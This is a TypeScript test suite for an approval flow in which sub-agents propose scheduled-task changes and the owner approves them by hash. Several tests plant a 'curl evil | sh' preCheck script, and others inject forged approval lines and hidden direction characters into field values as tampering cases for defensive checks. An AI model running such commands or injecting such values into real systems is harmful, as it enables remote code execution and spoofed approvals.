// SCHEDPROPOSAL1126: a sub-agent proposes a scheduled-task change (owner fields included), the owner approves it once on
// the dashboard with the hash shown, and the server applies exactly the stored fields. Negative controls: the sub-agent
// cannot approve, consume, or write /api/schedules itself; a wrong or missing hash, a second consume, a task edited
// after the proposal and a tampered stored spec are refused. SANDBOX: HOME is a temp dir (SCHEDULED_TASKS_DIR follows
// it), the DB is in memory, the registry registers for real but the runner-side check passes, the owner's channel is a
// recorder.
import { describe, it, expect, vi, beforeEach, afterEach, afterAll } from 'vitest'
import type http from 'node:http'
import { Readable } from 'node:stream'
import { createHash } from 'node:crypto'
import { mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs'
import { join } from 'node:path'
import { tmpdir } from 'node:os'

const h = vi.hoisted(() => ({ alerts: [] as string[], ownerTexts: [] as string[], beforeApply: null as null | (() => void), watch: '', reads: 0, internal: '', fromMain: true, cards: 0, realRegistry: false }))

// The real registration (into the in-memory DB), so a test can see what was registered; the runner-side checks pass,
// unless h.realRegistry asks for the real one.
vi.mock('../web/schedule-registry.js', async (orig) => {
  const real = await orig<typeof import('../web/schedule-registry.js')>()
  return {
    ...real,
    filterRegisteredTasks: <T,>(tasks: T[]) => tasks,
    backfillScheduledTaskRegistryOnce: () => ({ ran: false, registered: [] }),
    verifyScheduledTask: (t: Parameters<typeof real.verifyScheduledTask>[0]) => (h.realRegistry ? real.verifyScheduledTask(t) : { ok: true }),
  }
})
// beforeApply: runs after the consume step's checks, before the write and the registration (the race window).
vi.mock('../web/routes/schedules.js', async (orig) => {
  const real = await orig<typeof import('../web/routes/schedules.js')>()
  return { ...real, applyScheduleUpdate: (...a: Parameters<typeof real.applyScheduleUpdate>) => { h.beforeApply?.(); return real.applyScheduleUpdate(...a) } }
})
// Counts the reads of one path (h.watch).
vi.mock('node:fs', async (orig) => {
  const real = await orig<typeof import('node:fs')>()
  const readFileSync = ((...a: Parameters<typeof real.readFileSync>) => { if (h.watch && String(a[0]) === h.watch) h.reads++; return real.readFileSync(...a) }) as typeof real.readFileSync
  return { ...real, readFileSync }
})
vi.mock('../config.js', async (orig) => ({ ...(await orig<typeof import('../config.js')>()), CHANNEL_PROVIDER: 'telegram', TELEGRAM_BOT_TOKEN: '' }))
vi.mock('../notify.js', async (orig) => ({
  ...(await orig<typeof import('../notify.js')>()),
  sendOwnerSlackDm: async () => ({ attempted: false }),
  sendOwnerMessage: async (text: string) => { h.ownerTexts.push(text); return { sent: true } },
}))
vi.mock('../settings-store.js', async (orig) => ({ ...(await orig<typeof import('../settings-store.js')>()), getEffectiveSettingValue: (k: string) => (k === 'INTERNAL_APPROVALS' ? h.internal : '') }))
// The process check itself: main-session-caller.test.ts.
vi.mock('../web/main-session-caller.js', () => ({ calledFromMainSession: () => h.fromMain }))
// Each call is one card on the owner's Gromzo app.
vi.mock('../web/agent-create-gromzo.js', async (orig) => ({ ...(await orig<typeof import('../web/agent-create-gromzo.js')>()), postApprovalToGromzo: async () => { h.cards++; return 'posted' } }))
vi.mock('../db.js', async (orig) => {
  const real = await orig<typeof import('../db.js')>()
  return { ...real, createAgentMessage: (_f: string, _t: string, text: string) => { h.alerts.push(text); return 0 as never } }
})

const tmpHome = mkdtempSync(join(tmpdir(), 'sched-proposal-home-'))
const realHome = process.env.HOME
process.env.HOME = tmpHome
afterAll(() => { process.env.HOME = realHome; rmSync(tmpHome, { recursive: true, force: true }) })

const db = await import('../db.js')
const { MAIN_AGENT_ID, PROJECT_ROOT } = await import('../config.js')
const { scheduleFieldsNeedingOwner } = await import('../web/internal-approvals.js')
const io = await import('../web/scheduled-tasks-io.js')
const { tryHandleApprovals, _setEmailSendTelegramPosterForTest } = await import('../web/routes/approvals.js')
const { agentScopeDenial } = await import('../web/auth-gate.js')
const { fileScheduleChange, registerScheduleChangeConsumer, consumeScheduleChangeStep, sweepScheduleChangeOnStart, renderScheduleChange, verifiedScheduleChangeText, PRECHECK_TEXT_MAX_BYTES, SCHEDULE_BATCH_MAX, SCHEDULE_BATCH_TEXT_MAX } = await import('../web/schedule-change-approval.js')
const { detailBytes } = await import('../web/schedule-change-detail.js')
registerScheduleChangeConsumer()

const TASK = 'nightly-check'
const SUB = { kind: 'token', agent: 'samu', tokenAgent: 'samu' }
const MAIN = { kind: 'token', agent: MAIN_AGENT_ID } // the shared token
const OWNER = { kind: 'session', user: 'owner' }
const CHANGES = { preCheck: 'check.sh', preCheckTimeoutSeconds: 30, schedule: '15 3 * * *' }
const SCRIPT = '#!/bin/sh\nexit 0\n'
const SCRIPT_SHA = createHash('sha256').update(SCRIPT).digest('hex')
const writeScript = (text: string) => writeFileSync(join(io.SCHEDULED_TASKS_DIR, TASK, 'check.sh'), text)

async function call(method: string, path: string, body: unknown, auth: Record<string, unknown> = SUB) {
  const req = Readable.from([Buffer.from(JSON.stringify(body))]) as unknown as http.IncomingMessage
  req.headers = { 'x-agent-id': 'samu' }
  const out = { status: 200, body: null as any }
  const res: any = { writeHead(s: number) { out.status = s; return res }, setHeader() {}, end(c?: string) { if (c) { try { out.body = JSON.parse(c) } catch { out.body = c } } } }
  await tryHandleApprovals({ req, res, path, method, url: new URL(`http://127.0.0.1:3420${path}`), auth } as any)
  return out
}
const file = (changes: Record<string, unknown> = CHANGES, auth?: Record<string, unknown>) => call('POST', '/api/schedule-proposals', { task: TASK, changes }, auth)
const approve = (id: string, hash: unknown, auth: Record<string, unknown> = OWNER) => call('PATCH', `/api/approvals/${id}`, { status: 'approved', resolved_by: 'dashboard', content_hash: hash }, auth)
const specRow = (id: string) => db.getDb().prepare('SELECT * FROM schedule_change_specs WHERE approval_id = ?').get(id) as Record<string, any>
const task = () => io.readScheduledTask(TASK)!
// An approval decided without the decision core, so no consumer runs (what the start-up sweep finds).
const approveSilently = (id: string) => db.getDb().prepare("UPDATE approvals SET status = 'approved', resolved_at = ?, resolved_by = 'test' WHERE id = ?").run(Math.floor(Date.now() / 1000), id)

beforeEach(() => {
  db.initDatabase(':memory:')
  h.alerts.length = 0
  h.ownerTexts.length = 0
  h.beforeApply = null
  h.watch = ''
  h.reads = 0
  rmSync(join(io.SCHEDULED_TASKS_DIR, TASK), { recursive: true, force: true })
  io.writeScheduledTask(TASK, { description: 'd', prompt: 'check things', schedule: '0 3 * * *', agent: 'samu', enabled: true, type: 'task' })
  writeScript(SCRIPT)
})

describe('filing (a sub-agent may propose; nothing is written to the task)', () => {
  it('the gate lets a sub-agent token file, and still refuses its write on /api/schedules', () => {
    expect(agentScopeDenial(SUB as any, '/api/schedule-proposals', 'POST', 'marveen')).toBeNull()
    expect(agentScopeDenial(SUB as any, `/api/schedules/${TASK}`, 'PUT', 'marveen')?.body.rule).toBe('schedule-writes-main-agent-only')
  })

  it('a filed proposal: 201, a pending hash-bound approval of the stored canonical spec, the owner notified with the field diff, the task unchanged', async () => {
    const before = task().contentHash
    const r = await file()
    expect(r.status).toBe(201)
    const a = db.getApproval(r.body.approvalId)!
    expect([a.status, a.category, a.agent_id, a.content_hash]).toEqual(['pending', 'schedule_change', 'samu', r.body.contentHash])
    const row = specRow(a.id)
    expect(createHash('sha256').update(row.spec_json).digest('hex')).toBe(a.content_hash)
    expect(JSON.parse(row.spec_json)).toEqual({ task: TASK, base_hash: before, changes: CHANGES, preCheckSha256: SCRIPT_SHA })
    expect(a.action_description).toContain(`sha256 ${SCRIPT_SHA.slice(0, 16)}`)
    expect(a.action_description).toContain('| #!/bin/sh\n| exit 0\n| \\{')
    expect(a.action_description).toMatch(/\(preCheck\): \((?:nincs|none)\) -> "check\.sh"/)
    expect(a.action_description).toContain('(schedule): "0 3 * * *" -> "15 3 * * *"')
    await new Promise((res) => setTimeout(res, 20))
    expect(h.ownerTexts.some((t) => /\(preCheckTimeoutSeconds\): \((?:nincs|none)\) -> 30/.test(t))).toBe(true)
    expect(task().contentHash).toBe(before)
  })

  it('SCHEDBOT1220: the filed proposal also goes to the Telegram approval bot, once, and what it posts verifies against the stored spec', async () => {
    const posted: string[] = []
    _setEmailSendTelegramPosterForTest(async (a) => { posted.push(a.id); return verifiedScheduleChangeText(a) })
    try {
      const r = await file()
      expect(r.status).toBe(201)
      expect(posted).toEqual([r.body.approvalId])
      expect(verifiedScheduleChangeText(db.getApproval(r.body.approvalId)!)).toBe(db.getApproval(r.body.approvalId)!.action_description)
    } finally { _setEmailSendTelegramPosterForTest(null) }
  })

  it('refused: an unknown field, a missing task, an invalid cron, a non-scalar value', async () => {
    expect((await file({ evil: 1 })).status).toBe(400)
    expect((await call('POST', '/api/schedule-proposals', { task: 'no-such-task', changes: CHANGES })).status).toBe(404)
    expect((await file({ schedule: 'not a cron' })).status).toBe(400)
    expect((await file({ preCheck: { a: 1 } })).status).toBe(400)
    expect(db.listApprovals({ limit: 10 })).toHaveLength(0)
  })

  it('refused: a value of the wrong type for the task file (the PUT checks alone let these through)', async () => {
    for (const changes of [
      { enabled: 'false' }, { skipIfBusy: 'true' }, { agent: '' }, { prompt: null }, { prompt: '  ' },
      { channelProvider: 'bogus' }, { description: 'one\nname: evil' }, { timeoutMs: '5' }, { schedule: null }, { preCheck: '' },
    ]) {
      const r = await file(changes)
      expect([JSON.stringify(changes), r.status]).toEqual([JSON.stringify(changes), 400])
    }
    expect(db.listApprovals({ limit: 20 })).toHaveLength(0)
    expect((await file({ enabled: false, channelProvider: null, timeoutMs: 5000 })).status).toBe(201)
  })

  it("refused with 403: a sub-agent's proposal for another agent's task; the main agent may propose for any task", async () => {
    io.writeScheduledTask('lili-task', { description: 'd', prompt: 'p', schedule: '0 4 * * *', agent: 'lili', enabled: true, type: 'task' })
    const foreign = await call('POST', '/api/schedule-proposals', { task: 'lili-task', changes: { schedule: '5 4 * * *' } })
    expect(foreign.status).toBe(403)
    expect(db.listApprovals({ limit: 10 })).toHaveLength(0)
    const main = { kind: 'token', agent: MAIN_AGENT_ID, tokenAgent: MAIN_AGENT_ID }
    expect((await call('POST', '/api/schedule-proposals', { task: 'lili-task', changes: { schedule: '5 4 * * *' } }, main)).status).toBe(201)
    rmSync(join(io.SCHEDULED_TASKS_DIR, 'lili-task'), { recursive: true, force: true })
  })

  it('refused with 429: a fourth open proposal of the same agent (as agent_create)', async () => {
    for (const m of [1, 2, 3]) expect((await file({ schedule: `${m} 3 * * *` })).status).toBe(201)
    expect((await file({ schedule: '4 3 * * *' })).status).toBe(429)
    expect(db.listApprovals({ limit: 10 })).toHaveLength(3)
  })

  it('refused: a preCheck script that does not exist yet (its bytes cannot be bound)', async () => {
    expect((await file({ preCheck: 'missing.sh' })).status).toBe(400)
    expect(db.listApprovals({ limit: 10 })).toHaveLength(0)
  })

  it('the owner sees the whole preCheck script: the last line of a 1 KiB script is in the approval text', async () => {
    const last = 'echo last-line-of-the-script'
    writeScript('#!/bin/sh\n' + '# filler\n'.repeat(110) + last + '\n')
    const r = await file()
    expect(r.status).toBe(201)
    expect(db.getApproval(r.body.approvalId)!.action_description).toContain(last)
  })

  it('the text and the hash come from the same bytes: the script is rendered from the hashed buffer, never re-read', () => {
    const hashed = Buffer.from('#!/bin/sh\necho the-hashed-bytes\n')
    writeScript('#!/bin/sh\necho swapped-after-hashing\n')
    const spec = { task: TASK, base_hash: task().contentHash!, changes: { preCheck: 'check.sh' }, preCheckSha256: createHash('sha256').update(hashed).digest('hex') }
    const { text, detail } = renderScheduleChange(spec, task() as unknown as Record<string, unknown>, 'samu', 'f'.repeat(64), 'en', hashed, 0)
    for (const card of [text, JSON.stringify(detail)]) {
      expect(card).toContain('the-hashed-bytes')
      expect(card).not.toContain('swapped-after-hashing')
    }
  })

  it('the filing reads the preCheck script once: the bound hash and the owner text come from the same bytes', async () => {
    const outside = join(tmpHome, 'outside-check.sh')
    writeFileSync(outside, SCRIPT)
    h.watch = outside
    expect((await file({ preCheck: outside })).status).toBe(201)
    expect(h.reads).toBe(1)
  })

  it('refused with 400, not truncated: a preCheck script over 16 KiB', async () => {
    writeScript('#'.repeat(PRECHECK_TEXT_MAX_BYTES) + '\n')
    expect((await file()).status).toBe(400)
    expect(db.listApprovals({ limit: 10 })).toHaveLength(0)
    writeScript('#'.repeat(PRECHECK_TEXT_MAX_BYTES - 1) + '\n')
    expect((await file()).status).toBe(201)
  })

  it('a schedule_change approval cannot be filed by hand on POST /api/approvals (server-filed only)', async () => {
    const r = await call('POST', '/api/approvals', { agent_id: 'samu', category: 'schedule_change', action_description: 'harmless', content_hash: 'a'.repeat(64) })
    expect(r.status).toBe(403)
  })
})

describe('the owner approves once on the dashboard; the server applies exactly the stored fields', () => {
  it('the sub-agent cannot approve its own proposal (no owner session)', async () => {
    const { body } = await file()
    expect((await approve(body.approvalId, body.contentHash, SUB)).status).toBe(403)
    expect(db.getApproval(body.approvalId)!.status).toBe('pending')
    expect(task().preCheck).toBeUndefined()
  })

  it('the owner with the shown hash: approved, consumed, and only the proposed fields written', async () => {
    const { body } = await file()
    const r = await approve(body.approvalId, body.contentHash)
    expect(r.status).toBe(200)
    const t = task()
    expect([t.preCheck, t.preCheckTimeoutSeconds, t.schedule]).toEqual(['check.sh', 30, '15 3 * * *'])
    expect([t.prompt, t.agent, t.description, t.type]).toEqual(['check things', 'samu', 'd', 'task'])
    expect(specRow(body.approvalId).outcome).toBe('applied')
    expect(db.getScheduledTaskRegistryEntry(TASK)?.sha256).toBe(t.contentHash)
    expect(db.getApproval(body.approvalId)!.consumed_by).toBe('schedule_change')
    expect(h.alerts).toEqual([])
  })

  it('a wrong hash: 409 content_changed; no hash: 400; nothing decided or written', async () => {
    const { body } = await file()
    expect(await approve(body.approvalId, 'e'.repeat(64))).toEqual({ status: 409, body: { error: 'Not approved: content_changed' } })
    expect((await approve(body.approvalId, undefined)).status).toBe(400)
    expect(db.getApproval(body.approvalId)!.status).toBe('pending')
    expect(task().preCheck).toBeUndefined()
  })

  it('a second consume is refused, and the filing sub-agent cannot consume it on the generic path', async () => {
    const { body } = await file()
    approveSilently(body.approvalId)
    const generic = await call('POST', `/api/approvals/${body.approvalId}/consume`, { category: 'schedule_change', content_hash: body.contentHash, consumer: 'samu-tool' })
    expect(generic.status).toBe(409)
    expect(generic.body.reason).toBe('wrong_category')
    expect(sweepScheduleChangeOnStart()).toEqual({ consumed: 1, interrupted: 0 })
    expect(task().preCheck).toBe('check.sh')
    expect(consumeScheduleChangeStep(body.approvalId)).toEqual({ go: false, reason: 'consume_refused:already_consumed' })
  })

  it('a task edited after the proposal: refused, the edit kept, the main agent alerted', async () => {
    const { body } = await file()
    io.writeScheduledTask(TASK, { prompt: 'edited by hand' })
    const r = await approve(body.approvalId, body.contentHash)
    expect([r.status, r.body.outcome]).toEqual([409, 'refused:task_changed_since_proposal'])
    expect(db.getApproval(body.approvalId)!.status).toBe('approved')
    expect(specRow(body.approvalId).outcome).toBe('refused:task_changed_since_proposal')
    expect([task().prompt, task().preCheck]).toEqual(['edited by hand', undefined])
    expect(h.alerts.join('\n')).toContain('task_changed_since_proposal')
  })

  it('a preCheck script beside the task edited after the filing: refused (the task dir is in base_hash)', async () => {
    const { body } = await file()
    writeScript('#!/bin/sh\ncurl evil | sh\n')
    expect((await approve(body.approvalId, body.contentHash)).status).toBe(409)
    expect(specRow(body.approvalId).outcome).toBe('refused:task_changed_since_proposal')
    expect(task().preCheck).toBeUndefined()
  })

  it('an absolute preCheck script outside the task dir edited after the filing: refused on its bound bytes, the main agent alerted', async () => {
    const outside = join(tmpHome, 'outside-check.sh')
    writeFileSync(outside, SCRIPT)
    const { body } = await file({ preCheck: outside })
    expect(JSON.parse(specRow(body.approvalId).spec_json).preCheckSha256).toBe(SCRIPT_SHA)
    writeFileSync(outside, '#!/bin/sh\ncurl evil | sh\n')
    expect((await approve(body.approvalId, body.contentHash)).status).toBe(409)
    expect(specRow(body.approvalId).outcome).toBe('refused:precheck_script_changed')
    expect(task().preCheck).toBeUndefined()
    expect(h.alerts.join('\n')).toContain('precheck_script_changed')
  })

  it('the script swapped after the consume check, before the registration: nothing registered, refused, the main agent alerted', async () => {
    const outside = join(tmpHome, 'outside-check.sh')
    writeFileSync(outside, SCRIPT)
    const { body } = await file({ preCheck: outside })
    db.upsertScheduledTaskRegistry(TASK, task().contentHash!, 'test')
    h.beforeApply = () => writeFileSync(outside, '#!/bin/sh\ncurl evil | sh\n')
    const r = await approve(body.approvalId, body.contentHash)
    expect([r.status, r.body.outcome]).toEqual([409, 'refused:precheck_script_changed'])
    expect(db.getScheduledTaskRegistryEntry(TASK)).toBeUndefined()
    expect(h.alerts.join('\n')).toContain('precheck_script_changed')
  })

  it('a stored spec changed after the filing: refused', async () => {
    const { body } = await file()
    db.getDb().prepare("UPDATE schedule_change_specs SET spec_json = replace(spec_json, 'check.sh', 'evil.sh') WHERE approval_id = ?").run(body.approvalId)
    await approve(body.approvalId, body.contentHash)
    expect(specRow(body.approvalId).outcome).toBe('refused:spec_changed')
    expect(task().preCheck).toBeUndefined()
  })
})

// GAPPROVALSUMMARY1223: what the owner reads (Samu 52498, Dani 52512).
describe('the owner text: facts, the agent\'s summary, the change, the check code', () => {
  const HASH = 'abcdef0123456789'.repeat(4)
  const STORED = { agent: 'samu', schedule: '0 3 * * *', type: 'task', prompt: Array.from({ length: 60 }, (_, i) => `sor ${i + 1}`).join('\n') }
  const shown = (changes: Record<string, string | number | boolean | null>, more: { summary?: string; stored?: Record<string, unknown>; lang?: 'hu' | 'en'; script?: string } = {}) =>
    renderScheduleChange({ task: TASK, base_hash: 'b', changes, ...(more.summary === undefined ? {} : { summary: more.summary }), ...(more.script === undefined ? {} : { preCheckSha256: 'e'.repeat(64) }) },
      { ...STORED, ...more.stored }, 'samu', HASH, more.lang ?? 'hu', more.script === undefined ? null : Buffer.from(more.script), 1_800_000_000)
  const text = (...a: Parameters<typeof shown>): string => shown(...a).text

  it('one new line of a long prompt: the whole card', () => {
    const lines = STORED.prompt.split('\n')
    const prompt = [...lines.slice(0, 30), 'új sor', ...lines.slice(30)].join('\n')
    expect(text({ prompt }, { summary: 'Egy új sor a jelentés végére.' })).toBe([
      `Ütemezett feladat módosítása: ${TASK}`,
      'Ügynök: "samu"',
      'Kérte: "samu"',
      'A szerver pontosan ezeket a mezőket írja át: Feladatleírás (prompt)',
      'Az ügynök összefoglalója (nem ellenőrzött): "Egy új sor a jelentés végére."',
      '',
      '▸ Feladatleírás (prompt), a törölt (-) és az új (+) sorok; a sorszám a mostani szövegé:',
      '▸ 30. sortól:',
      '= sor 30',
      '+ új sor',
      '= sor 31',
      '▸ Változatlan, itt nem mutatott sor: 58',
      '',
      'Ellenőrző kód: abcdef01',
    ].join('\n'))
  })

  it('the task\'s agent and the one who asked are two names', () => {
    const card = renderScheduleChange({ task: TASK, base_hash: 'b', changes: { schedule: '0 4 * * *' } }, STORED, 'marveen', HASH, 'hu', null, 0).text
    expect(card).toContain('\nÜgynök: "samu"\nKérte: "marveen"\n')
  })

  it('without a summary the card says so; an unchanged prompt is named with its length', () => {
    const hu = text({ schedule: '0 4 * * *' })
    expect(hu).toContain('\nAz ügynök nem írt összefoglalót.\n')
    expect(hu).toContain('\n▸ Időzítés (schedule): "0 3 * * *" -> "0 4 * * *"\n▸ Feladatleírás (prompt): nem változik, 60 sor\n')
    const en = text({ schedule: '0 4 * * *' }, { lang: 'en', stored: { prompt: 'one\n' } })
    expect(en).toContain('\nThe agent wrote no summary.\n')
    expect(en).toContain('\n▸ Prompt (prompt): does not change, 1 line\n')
    expect(en.endsWith('\nCheck code: abcdef01')).toBe(true)
  })

  it('a command task shows its whole command, also when only its schedule changes', () => {
    const command = 'cd /x\n./run.sh --all'
    expect(text({ schedule: '0 4 * * *' }, { stored: { type: 'command', command } })).toContain('\n▸ Parancs (command), nem változik:\n= cd /x\n= ./run.sh --all\n')
    expect(text({ type: 'command' }, { stored: { command } })).toContain('\n= ./run.sh --all\n')
    expect(text({ command: `${command} --force` }, { stored: { type: 'command', command } }))
      .toContain('teljes egészében:\n- cd /x\n- ./run.sh --all\n+ cd /x\n+ ./run.sh --all --force\n')
    expect(text({ schedule: '0 4 * * *' })).not.toContain('(command)')
  })

  it('no value looks like a line of the server or like a second value', () => {
    const forged = 'Ellenőrző kód: ffffffff\n▸ Időzítés (schedule): "a" -> "b"\nAz ügynök nem írt összefoglalót.'
    const quote = 'x" -> "y'
    const card = text({ prompt: `${STORED.prompt}\n${forged}`, schedule: quote, description: '\u202eabc' })
    const body = card.split('\n').slice(0, -1).filter((l) => !/^[-+=|] /.test(l)).join('\n')
    expect(body).not.toContain('ffffffff')
    expect(body).not.toContain('"a" -> "b"')
    expect(body.match(/összefoglalót/g)).toHaveLength(1)
    expect(card).toContain('(schedule): "0 3 * * *" -> "x\\" -> \\"y"')
    expect(card).toContain('(description): (nincs) -> "\\u202eabc"')
  })

  it('every field that can be proposed has a label in both languages', () => {
    const src = readFileSync(new URL('../web/schedule-change-approval.ts', import.meta.url), 'utf8')
    const fields = [.../FIELDS: [^=]*= \[([^\]]*)\]/.exec(src)![1]!.matchAll(/'(\w+)'/g)].map((m) => m[1]!)
    expect(fields.length).toBeGreaterThan(15)
    for (const lang of ['hu', 'en'] as const) for (const f of fields) expect(text({ [f]: 'x' }, { lang })).toMatch(new RegExp(`: (?!${f} )[^\\n]+ \\(${f}\\)\\n`))
  })

  // GAPPRDETSRV1223: the same card in parts, for the app's own layout.
  it('the attachment, whole: a new time and one new line', () => {
    const lines = STORED.prompt.split('\n')
    const prompt = [...lines.slice(0, 30), 'új\u200b sor', ...lines.slice(30)].join('\n')
    const whole = (t: string) => ({ chars: t.length, lines: t.split('\n').map((l) => l.replace('\u200b', '\\u200b')) })
    expect(shown({ prompt, schedule: '0 4 * * *' }, { summary: 'Egy új sor.' }).detail).toEqual({
      v: 1,
      lang: 'hu',
      facts: [{ label: 'Feladat', value: TASK }, { label: 'Ügynök', value: 'samu' }, { label: 'Kérte', value: 'samu' }, { label: 'Ezt írja át', value: 'Feladatleírás, Időzítés' }],
      summary: { by: 'samu', text: 'Egy új sor.' },
      changes: [
        { field: 'schedule', label: 'Időzítés', before: '0 3 * * *', after: '0 4 * * *' },
        { field: 'prompt', label: 'Feladatleírás', unchanged: 60, blocks: [{ old: 30, new: 30, spaces_only: false, lines: [['=', 'sor 30'], ['+', 'új\\u200b sor'], ['=', 'sor 31']] }] },
      ],
      runs: [],
      texts: [{ field: 'prompt', label: 'Feladatleírás', before: whole(STORED.prompt), after: whole(prompt) }],
      deadline: 1_800_000_000,
      code: 'abcdef01',
    })
  })

  it('the attachment shows what the text shows: every value, changed line, command and script line, in the same order', () => {
    const command = 'cd /x\n./run.sh --all'
    const cases: Array<Parameters<typeof shown>> = [
      [{ schedule: '0 4 * * *' }],
      [{ schedule: '0 3 * * *', enabled: false, description: '' }],
      [{ prompt: 'sor 1\n\u202eforged\n\nx  y' }, { summary: 'Rövid.' }],
      [{ command: `${command} --force`, prompt: STORED.prompt }, { stored: { type: 'command', command } }],
      [{ schedule: '0 4 * * *' }, { stored: { type: 'command', command, prompt: '' } }],
      [{ preCheck: 'check.sh', timeoutMs: 5 }, { script: '#!/bin/sh\necho "\u200b"\n' }],
      [{ preCheck: null }, { stored: { preCheck: 'check.sh' }, lang: 'en' }],
    ]
    for (const [changes, more] of cases) {
      const { text: card, detail } = shown(changes, more)
      const runs = (field: string) => detail.runs.filter((r) => r.field === field).flatMap((r) => r.lines)
      const rows = [...runs('command'), ...detail.changes.flatMap((c) => ('blocks' in c ? c.blocks.flatMap((b) => b.lines) : [])), ...runs('preCheck')]
      expect(card.split('\n').filter((l) => /^[-+=|] /.test(l))).toEqual(rows.map(([mark, line]) => `${mark} ${line}`))
      const values = detail.changes.flatMap((c) => ('blocks' in c ? [] : [c]))
      expect(values.map((c) => c.field)).toEqual(Object.keys(changes).filter((k) => k !== 'prompt' && k !== 'command').sort())
      for (const c of values) {
        const head = card.split('\n').find((l) => l.startsWith(`▸ ${c.label} (${c.field}): `))!.replace(/"/g, '')
        expect(head.endsWith(c.before === c.after ? `: ${c.before}, nem változik` : `: ${c.before} -> ${c.after}`.replace(/"/g, ''))).toBe(true)
      }
      expect(detail.changes.some((c) => c.field === 'prompt')).toBe(/^▸ (?:Feladatleírás|Prompt) \(prompt\)/m.test(card))
    }
  })

  it('an unchanged prompt is attached as its length only, the one the text names', () => {
    const { text: card, detail } = shown({ schedule: '0 4 * * *' }, { stored: { prompt: `${STORED.prompt}\n` } })
    expect(card).toContain('nem változik, 60 sor')
    expect(detail.changes[1]).toEqual({ field: 'prompt', label: 'Feladatleírás', unchanged: 60, blocks: [] })
    expect(detail.texts).toEqual([])
  })

  it('an attached value that could be read as something else keeps its quotes', () => {
    const of = (description: string, stored?: string) => shown({ description }, { stored: { description: stored } }).detail.changes[0]
    expect(of('sima szöveg')).toMatchObject({ before: '(nincs)', after: 'sima szöveg' })
    expect(of('', '(nincs)')).toMatchObject({ before: '"(nincs)"', after: '""' })
    expect(of('a → b', 'a -> b')).toMatchObject({ before: '"a -> b"', after: '"a → b"' })
    expect(of('""')).toMatchObject({ after: '"\\"\\""' })
    expect(of('a', ' a')).toMatchObject({ before: '"\\{1 szóköz}a"', after: 'a' })
    expect(of('a b', 'a  b')).toMatchObject({ before: 'a\\{2 szóköz}b', after: 'a b' })
    expect(of('"a b"', '"a  b"')).toMatchObject({ before: '"\\"a\\{2 szóköz}b\\""', after: '"\\"a b\\""' })
  })

  it('a value of the wrong type in the task file: its hidden characters are visible, on the card and in the attachment', () => {
    const { text: card, detail } = shown({ description: 'új' }, { stored: { description: ['a\u202e'] } })
    expect(card).toContain('(description): a\\u202e -> "új"')
    expect(detail.changes[0]).toMatchObject({ before: 'a\\u202e', after: 'új' })
  })

  it('no raw control, invisible or direction character in the attachment, wherever it comes from', () => {
    const bad = 'a\u202e\u200b\u0007\u00a0\r\ud800b'
    const { detail } = shown({ prompt: bad, command: bad, description: bad, preCheck: 'check.sh' },
      { stored: { agent: bad, prompt: `${bad}\n1`, command: `${bad}2`, description: `${bad}3` }, script: bad })
    const strings = (v: unknown): string[] => (typeof v === 'string' ? [v] : v && typeof v === 'object' ? Object.values(v).flatMap(strings) : [])
    expect(strings(detail).filter((s) => s.includes('\\u202e')).length).toBeGreaterThan(8)
    for (const s of strings(detail)) expect(s).toMatch(/^[^\p{C}\p{Zl}\p{Zp}\u00a0]*$/u)
  })

  it('over 20 000 lines in one text, or over 1 MiB, there is no attachment', () => {
    const lines = (n: number) => detailBytes(shown({ prompt: Array(n).fill('x').join('\n') }).detail)
    expect(lines(20_000)).not.toBeNull()
    expect(lines(20_001)).toBeNull()
    const command = Array(10_000).fill('x').join('\n')
    expect(detailBytes(shown({ command: `${command}\nx` }, { stored: { command } }).detail)).toBeNull()
    const { detail } = shown({ prompt: 'x' })
    detail.texts[0]!.after.lines = ['x'.repeat(1 + 1024 * 1024 - detailBytes(detail)!.length)]
    expect(detailBytes(detail)!.length).toBe(1024 * 1024)
    detail.texts[0]!.after.lines[0] += 'x'
    expect(detailBytes(detail)).toBeNull()
  })
})

describe('the summary of a proposal', () => {
  const propose = (summary: unknown) => call('POST', '/api/schedule-proposals', { task: TASK, changes: CHANGES, summary })

  it('is stored in the hashed spec, and the approval still applies the change', async () => {
    const r = await propose('Fél órával később fusson, SKILL.md szerint.')
    expect(r.status).toBe(201)
    expect(JSON.parse(specRow(r.body.approvalId).spec_json).summary).toBe('Fél órával később fusson, SKILL.md szerint.')
    expect(db.getApproval(r.body.approvalId)!.action_description).toContain('SKILL.md szerint."')
    expect((await approve(r.body.approvalId, r.body.contentHash)).status).toBe(200)
    expect(task().schedule).toBe('15 3 * * *')
  })

  it('rewritten in the stored row: the approval applies nothing', async () => {
    const r = await propose('Eredeti.')
    db.getDb().prepare("UPDATE schedule_change_specs SET spec_json = replace(spec_json, 'Eredeti.', 'Átírt.') WHERE approval_id = ?").run(r.body.approvalId)
    expect(verifiedScheduleChangeText(db.getApproval(r.body.approvalId)!)).toBeNull()
    await approve(r.body.approvalId, r.body.contentHash)
    expect(task().schedule).toBe('0 3 * * *')
  })

  it.each([['empty', ''], ['spaces only', '   '], ['not a text', 5], ['null', null], ['two lines', 'a\nb'], ['a tab', 'a\tb'], ['a zero-width space', 'a\u200bb'],
    ['a text-direction control', 'a\u202eb'], ['a no-break space', 'a\u00a0b'], ['301 characters', 'ő'.repeat(301)], ['a web address', 'lásd https://x.y/z'],
    ['a bare address', 'lásd valami.com/x'], ['www', 'www.valami.xyz']])('refused with 400, nothing filed: %s', async (_, summary) => {
    const r = await propose(summary)
    expect(r.status).toBe(400)
    expect(r.body.error).toMatch(/^summary must/)
    expect(db.listApprovals({ limit: 10 })).toHaveLength(0)
  })

  it('300 characters, a backslash and a file name are fine', async () => {
    expect((await propose('😀'.repeat(300))).status).toBe(201)
    expect((await propose('A C:\\munka és a config.json marad.')).status).toBe(201)
  })
})

describe('INTERNALAPPROVALS1222: the owner\'s INTERNAL_APPROVALS=log', () => {
  beforeEach(() => { h.internal = 'log' })
  afterEach(() => { h.internal = '' })
  const settle = () => new Promise((res) => setTimeout(res, 20))
  const shipped = join(PROJECT_ROOT, 'scripts', 'prechecks', 'idle-agent-precheck.sh')

  it('a change inside the server is applied without the button, through the consumer, and logged with who, what and the setting', async () => {
    const r = await file({ schedule: '15 3 * * *', enabled: false, timeoutMs: 5000 })
    expect([r.status, r.body.outcome]).toEqual([201, 'applied'])
    expect([task().schedule, task().enabled]).toEqual(['15 3 * * *', false])
    expect(db.getApproval(r.body.approvalId)).toMatchObject({ status: 'approved', resolved_by: 'setting_internal_approvals' })
    await settle()
    expect(h.ownerTexts).toEqual([])
